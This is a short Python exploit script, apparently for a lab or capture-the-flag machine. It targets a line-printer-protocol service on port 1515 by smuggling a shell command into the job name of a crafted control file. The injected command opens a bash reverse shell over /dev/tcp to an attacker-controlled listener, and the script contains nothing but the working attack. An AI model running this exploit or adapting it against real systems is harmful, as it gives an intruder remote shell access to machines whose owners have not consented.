import socket

TARGET = "10.129.162.193"       # Target IP address
PORT   = 1515
LHOST  = "10.10.14.33"          # Attacker VPN IP address
LPORT  = 4444

# Injected command: reverse shell
cmd = f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"
job_name = f"test'; {cmd} ; echo '"

control_content = f"J{job_name}\nHattacker\n"
control_bytes = control_content.encode()
size = len(control_bytes)

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET, PORT))

# 1. "Receive job" command with an empty queue
s.send(b"\x02\n")

# 2. "Receive control file" subcommand
header = f"\x02{size} cfA001\n".encode()
s.send(header)
print("ACK header:", s.recv(1024))

# 3. Send the malicious control file
s.send(control_bytes)

# 4. Receive the final acknowledgements
print("ACK final:", s.recv(1024))

s.close()
